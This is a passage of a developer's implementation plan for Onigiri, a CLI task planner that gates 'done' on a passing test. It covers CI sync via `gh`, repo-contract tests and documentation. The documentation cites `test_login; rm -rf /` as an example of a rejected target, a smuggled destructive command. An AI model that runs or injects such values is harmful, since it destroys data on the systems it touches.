    sc.add_argument("repo", help="repo identity, path, directory name, or item key")
    sc.add_argument("--branch", help="restrict to the latest run on this branch")
    sc.add_argument("--artifact", default=ci.ARTIFACT_NAME,
                    help=f"JUnit artifact name (default: {ci.ARTIFACT_NAME})")
```

In `_dispatch`, add a case after `case "repo":`:

```python
        case "sync-ci":
            target_repo = repos.require_repo(conn, args.repo)
            updated = ci.sync(
                conn, target_repo, branch=args.branch, artifact=args.artifact,
                actor="ci",
            )
            _emit(
                [{"key": k, "test_status": s} for k, s in updated],
                j,
                "\n".join(f"{s:<6} {k}" for k, s in updated) or "nothing matched",
            )
```

Add `ci.CIError` to the `except` clause in `main` — a network or `gh` problem
must print one line, not a traceback:

```python
    except (KeyError, ValueError, sqlite3.IntegrityError,
            repos.ConfigError, items.DoneGateError, ci.CIError) as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2
```

- [ ] **Step 6: Write the CLI tests**

Append to `tests/test_cli.py`:

```python
def test_sync_ci_without_gh_exits_2(home, capsys, tmp_path, monkeypatch) -> None:
    from onigiri import ci

    def boom(*a, **k):
        raise FileNotFoundError(2, "No such file or directory", "gh")

    d = tmp_path / "auth"
    d.mkdir()
    run("repo", "add", str(d))
    monkeypatch.setattr(ci.subprocess, "run", boom)
    capsys.readouterr()
    assert run("sync-ci", str(d)) == 2
    assert "gh" in capsys.readouterr().err


def test_sync_ci_on_an_unknown_repo_exits_2(home, capsys) -> None:
    assert run("sync-ci", "not-a-repo") == 2
```

- [ ] **Step 7: Run the full suite with coverage**

Run: `uv run pytest`
Expected: all pass, coverage at or above the 80% floor.

- [ ] **Step 8: Commit**

```bash
cd /Users/tannerkunz/coding/onigiri
git add src/onigiri/ci.py src/onigiri/cli.py tests/test_ci.py tests/test_cli.py
git commit -m "feat: pull per-test CI results from a JUnit artifact via gh"
```

---

### Task 9: The repo contract — documentation and the one-way invariant

Spec §13 draws a line: *a stable identifier in the repo is good, mutable
planner state in the repo is the bug.* Onigiri reads `.onigiri.toml` and writes
nothing back. This task documents the contract for anyone writing a
`.onigiri.toml`, and adds the test that keeps the invariant true.

The template repo's own changes (§13 items 1–4 and 6 — the `__PLACEHOLDER__`
row, retiring `TODO.md`, the CI artifact upload) live in that repository and are
out of scope here. What belongs here is the contract they have to satisfy.

**Files:**
- Create: `docs/testing.md`
- Modify: `README.md`
- Test: `tests/test_repo_contract.py`

**Interfaces:**
- Consumes: everything from Tasks 1–8.
- Produces: no new code interfaces. `docs/testing.md` is the reference a repo
  author follows to make their repo Onigiri-manageable.

- [ ] **Step 1: Write the failing invariant test**

`tests/test_repo_contract.py`:
```python
import shlex
import sys
from pathlib import Path

import pytest

from onigiri import cli

PY = shlex.quote(sys.executable)
CONFIG = (
    "[project]\n"
    'key = "AUTH"\n\n'
    "[commands]\n"
    f'test = "{PY} -c pass {{target}}"\n'
)


@pytest.fixture
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("ONIGIRI_HOME", str(tmp_path / "home"))
    return tmp_path


def run(*args: str) -> int:
    return cli.main(list(args))


def _snapshot(root: Path) -> dict[str, float]:
    return {
        str(p.relative_to(root)): p.stat().st_mtime
        for p in sorted(root.rglob("*"))
        if p.is_file()
    }


def test_onigiri_never_writes_into_a_managed_repo(home, tmp_path) -> None:
    """Planner state in the repo is the failure mode this rule exists to stop.

    Status on disk and status in the database disagree, and a dispatcher loops
    forever on work it already finished. Repo to planner is a name; planner to
    repo is nothing at all.
    """
    d = tmp_path / "auth"
    (d / "tests").mkdir(parents=True)
    (d / "tests" / "test_auth.py").write_text("def test_login(): pass\n")
    (d / ".onigiri.toml").write_text(CONFIG, encoding="utf-8")

    run("repo", "add", str(d))
    run("add", "--kind", "task", "--title", "Log in", "--slug", "AUTH",
        "--repo", str(d), "--test", "tests/test_auth.py::test_login")

    before = _snapshot(d)
    assert run("test", "AUTH-1") == 0
    assert run("set", "AUTH-1", "--status", "done") == 0
    assert run("set", "AUTH-1", "--priority", "5") == 0
    assert _snapshot(d) == before, "Onigiri wrote into the managed repo"


def test_the_project_key_is_read_but_never_written(home, tmp_path) -> None:
    d = tmp_path / "auth"
    d.mkdir()
    (d / ".onigiri.toml").write_text(CONFIG, encoding="utf-8")
    original = (d / ".onigiri.toml").read_text(encoding="utf-8")

    run("repo", "add", str(d))
    run("add", "--kind", "project", "--title", "Auth", "--slug", "AUTH",
        "--repo", str(d))
    assert (d / ".onigiri.toml").read_text(encoding="utf-8") == original
```

- [ ] **Step 2: Run the tests to verify they pass**

Run: `uv run pytest tests/test_repo_contract.py -v`
Expected: both pass on the first try. This is a characterization test — it
should be green already, and it fails loudly the day someone adds a write-back.

- [ ] **Step 3: Write `docs/testing.md`**

````markdown
# Making a repo Onigiri-manageable

Onigiri runs one test and records whether it passed. To do that it needs two
things from your repo, and it takes nothing else.

## 1. `.onigiri.toml` at the repo root

Git-tracked, code-reviewed, and the **only** source of the command Onigiri
executes. Nothing an agent writes to the database can change it.

```toml
[project]
key = "AUTH"          # stable identifier; makes a clone self-describing

[commands]
test    = "uv run pytest {target}"
collect = "uv run pytest --collect-only -q {target}"
lint    = "uv run ruff check"

[limits]
timeout = 300         # seconds; default 300
```

`{target}` must appear as a **standalone argument**, not embedded in a larger
one. `pytest {target}` is valid; `pytest --junitxml={target}` is rejected,
because Onigiri substitutes an argv element rather than interpolating a string.

If `[commands].test` is missing, `oni test` refuses. It will not guess.

`collect` is optional but strongly recommended: `oni add --test ...` runs it as
a dry-run so a mistyped node id fails while you are looking at it, instead of
three days later at the Done gate.

## 2. One command per stack

| stack  | `test`                          | `collect`                                 |
|--------|---------------------------------|-------------------------------------------|
| pytest | `pytest {target}`               | `pytest --collect-only -q {target}`       |
| vitest | `vitest run {target}`           | `vitest list {target}`                    |
| jest   | `jest -t {target}`              | `jest --listTests {target}`               |
| cargo  | `cargo test {target}`           | `cargo test --no-run {target}`            |
| go     | `go test -run {target} ./...`   | `go test -run {target} -list . ./...`     |

## 3. What a `test_target` may contain

Targets are stored in the database and are writable by agents, so they are
validated before they are ever persisted:

- letters, digits, and `_ . / : - [ ] space` only — every shell metacharacter
  is rejected;
- no `..` path segment;
- the file portion (everything before the first `::`) must resolve inside the
  repo, symlinks followed.

`tests/test_auth.py::test_login` is fine. `tests/test_auth.py::test_login[case-1]`
is fine. `tests/test_auth.py::test_login; rm -rf /` is rejected at write time,
and would be one inert argv element even if it were not.

## 4. Upload a JUnit XML artifact from CI

`oni sync-ci REPO` downloads the latest run's artifact named `junit` and maps
per-test node ids onto individual tasks. Without it, CI can only tell you that
a whole project is red.

```yaml
- run: uv run pytest --junitxml=junit.xml
- uses: actions/upload-artifact@v4
  if: always()
  with:
    name: junit
    path: junit.xml
```

vitest and jest both have JUnit reporters that emit the same shape.

## 5. What Onigiri will never do to your repo

Onigiri reads `.onigiri.toml` and runs your test command. It writes **nothing**
into the repo — no status file, no checklist, no ids. Task status lives in one
place, the database. A status that exists in two places is a status that
disagrees with itself, and a dispatcher that loops forever on finished work.

Repo to planner is a name. Planner to repo is nothing.
````

- [ ] **Step 4: Add a section to `README.md`**

Append:

```markdown
## The test gate

A task is done when its test is green.

```bash
oni repo add ~/code/auth                       # register a repo
oni add --kind task --title "Log in" \
        --repo ~/code/auth \
        --test tests/test_auth.py::test_login  # dry-run checks the target exists
oni test AUTH-1                                # runs it; exit 0 green, 1 red
oni set AUTH-1 --status done                   # refused until it is green
oni sync-ci AUTH                               # or learn the result from CI
```

Overriding is possible and recorded:

```bash
oni set AUTH-1 --status done --force --reason "flaky runner, verified by hand"
```

The command comes from the repo's git-tracked `.onigiri.toml`; the target comes
from the database. See [docs/testing.md](docs/testing.md) for the contract a
managed repo has to satisfy.
```

- [ ] **Step 5: Run the whole suite one more time**

Run: `uv run pytest`
Expected: all pass, coverage at or above 80%.

- [ ] **Step 6: Commit**

```bash
cd /Users/tannerkunz/coding/onigiri
git add docs/testing.md README.md tests/test_repo_contract.py
git commit -m "docs: document the managed-repo contract and pin the one-way invariant"
```

---

## Self-Review

Run after the plan is written, before execution begins.

### 1. Spec coverage

| Spec §  | Requirement | Task |
|---------|-------------|------|
| 5.1 | `.onigiri.toml` at repo root, git-tracked | 2 |
| 5.1 | `[project] key`, `[commands] test/collect/lint`, `[limits] timeout` | 2 |
| 5.1 | Parsed with stdlib `tomllib`, not `[tool.onigiri]` in `pyproject.toml` | 2 |
| 5.2 | Command from the file, target from the database | 2, 4 |
| 5.2 | `shlex.split` the template | 4 (`build_argv`) |
| 5.2 | Replace the `{target}` **element**, never re-split | 4 (`build_argv`) |
| 5.2 | Validate the target before it is persisted | 3, 5 |
| 5.2 | `subprocess.run(..., shell=False, cwd=repo.path, timeout=...)` | 4 — see the deviation note below |
| 5.2 | Exit 0 green, non-zero red, write `test_ran_at` and an event | 7 (`record_test_result`) |
| 5.3 | `collect` dry-run at write time, fails synchronously | 5 |
| 5.3 | No `collect` configured → stored unvalidated and flagged | 5 (warning on stderr) |
| 5.4 | `--status done` refused when `kind='task'` and not green | 6 |
| 5.4 | `--force` with a required reason, recorded as an event | 6 |
| 5.4 | One enforcement point in core, not in the CLI and again in the UI | 6 (`items.update_item`) |
| 5.5 | On demand only, never scheduled | 7 — nothing in this plan adds a scheduler |
| 5.6 | `gh run list` → `gh run download` → parse → update, one event each | 8 |
| 5.6 | Outbound only, no stored secrets | 8 |
| 5.6 | Per-test JUnit node ids, not per-suite | 8 (`parse_junit`, `_node_ids`) |
| 6   | `oni repo add PATH`, `oni repo ls`, `--json` on every command | 1, 7, 8 |
| 13  | `.onigiri.toml` contract and the per-stack `{target}` table | 9 (`docs/testing.md`) |
| 13  | JUnit artifact upload requirement | 9 (documented; the workflow lives in the template repo) |
| 13  | Repo to planner is a name; planner to repo is nothing | 9 (`test_onigiri_never_writes_into_a_managed_repo`) |

**Gaps, stated rather than hidden:**

- Spec §5.7 (`/oni-file`, the AI-session filing skill) is a separate deliverable
  and is not in this plan. It writes items; it does not touch the test gate.
- Spec §13 items 1–4 and 6 change the *project template* repository, not this
  one. Task 9 documents the contract they must satisfy; the template edits are
  a separate change in a separate repo.
- Spec §5.6's suggested `pre-push` hook is a one-line convenience the user can
  add once `oni test` exists. No task builds it.

**One deliberate deviation from the spec text.** §5.2 step 4 says
`subprocess.run(argv, shell=False, cwd=repo.path, timeout=..., capture_output=True)`.
Task 4 uses `subprocess.Popen` with `start_new_session=True` and `os.killpg`
instead. Reason: `subprocess.run`'s timeout kills only the direct child, and its
internal `communicate()` then blocks on a grandchild that still holds the pipe.
`uv run pytest` is exactly that shape — two processes deep — so the spec's
literal form would hang on the case the spec is trying to handle. Every other
property is unchanged: an argv list, `shell=False`, `cwd=repo.path`, a timeout,
captured output. `test_a_hung_process_is_killed_at_the_timeout_and_recorded_red`
asserts the runner returns in under 20 seconds against a 60-second sleep.

### 2. Placeholder scan

Checked for `TBD`, `TODO`, `implement later`, `add error handling`,
`add validation`, `handle edge cases`, `write tests for the above`,
`similar to Task N`. None present.

Every code step contains the code to write. The three tasks that modify
`cli.py` (5, 6, 7, 8) each restate the full body of the `case` block they
change rather than describing a delta, because those blocks are edited more
than once across the plan and an engineer may read the tasks out of order.

### 3. Type consistency against the implemented source

Checked against the code actually on disk at
`/Users/tannerkunz/coding/onigiri/src/onigiri/`, not against Plan 1's text.

| Name | Signature this plan assumes | Verified |
|---|---|---|
| `Item` fields | `id, key, kind, parent_id, path, repo_id, title, body, type, status, test_target, test_status, test_ran_at, priority, position, due, created_at, updated_at, done_at` | `models.py` — matches, including `repo_id` and `test_ran_at`, which already exist |
| `Item.from_row` | `cls(**{k: row[k] for k in cls.__slots__})` | `models.py` — `Repo` in Task 1 copies this exactly |
| `items.create_item` | `(conn, *, kind, title, parent_key, project_slug, body, type, test_target, due, priority, actor, at)` | `items.py` — matches; Task 5 inserts validation without changing the signature |
| `items.update_item` | `(conn, key, *, title, body, status, type, priority, position, test_target, test_status, due, actor, at)` | `items.py` — matches; Tasks 1/6 add `repo_id`, `force`, `reason` |
| `items.UPDATABLE` | tuple of field names | `items.py` — Task 1 appends `"repo_id"`; `force`/`reason` are not fields and are correctly absent |
| `items.require_item` | `(conn, key) -> Item` | `items.py` — matches |
| `events.record` | `(conn, *, field, new, old=None, item_key=None, note_slug=None, actor='human', at=None) -> None`, does **not** commit | `events.py` — matches; Task 6's `done_forced` and Task 7's `test_timeout` both land inside the caller's transaction |
| `keys.now` | `() -> str` | `keys.py` — matches |
| `db.connect` | `(path, *, read_only=False) -> sqlite3.Connection` with `row_factory = sqlite3.Row` | `db.py` — matches; every `row["col"]` access in this plan depends on it |
| `repo` table | `id, identity, path, added_at`, `identity` UNIQUE, STRICT | `schema.sql` — matches `models.Repo` exactly; **no migration is needed** |
| `item.repo_id` | `INTEGER REFERENCES repo(id)` | `schema.sql` — already present |
| `item.test_status` | `CHECK (test_status IN ('none','red','green'))` | `schema.sql` — `runner.TestRun.status` only ever produces `'green'` or `'red'`, so no write can violate it |
| `item.path` | materialized `/`-joined key chain | `keys.compute_path` — `repos.repo_for_item` and `ci._targeted_items` both rely on this |

Cross-task name checks:

- `runner.TestRun` field names are identical in Task 4 (definition), Task 7
  (`record_test_result`, the CLI, and the synthetic construction in tests), and
  Task 8 (`ci.sync`): `status, argv, returncode, stdout, stderr, timed_out, duration_s`.
- `runner.validate_target(target, repo_path=None)` — same two-argument form in
  Task 3, `items.create_item` (one argument), `items.update_item` (two), and
  `cli._check_target` (two).
- `runner.run_test(repo_path, template, target, *, timeout)` — same four-argument
  form in Task 4, `cli._check_target` (collect), and the `test` subcommand.
- `repos.load_config` returns `RepoConfig`; `.collect` and `.test` are read in
  Task 5 and Task 7 respectively, `.timeout` in both.
- `repos.require_repo` raises `KeyError`; `repos.load_config` and
  `repos.require_command` raise `ConfigError`; `runner.validate_target` and
  `runner.build_argv` raise `ValueError` subclasses; `items.update_item` raises
  `DoneGateError`; `ci` raises `CIError`. `cli.main`'s `except` clause names all
  five families by the end of Task 8.
- The exception tuple in `cli.main` is widened three times — Task 5 adds
  `repos.ConfigError`, Task 6 adds `items.DoneGateError`, Task 8 adds
  `ci.CIError` — and each task shows the full clause rather than a delta.

### 4. Corrections made during review

- `runner.py` imports **stdlib only** — it does not import `onigiri.models`, as
  an earlier draft of the Global Constraints claimed. Corrected above.
- The target allowlist uses `\A ... \Z`, not `^ ... $`: `$` also matches
  immediately before a trailing newline, so `^...$` would have accepted
  `"test_x\n"`. Task 3 has a test for exactly this.
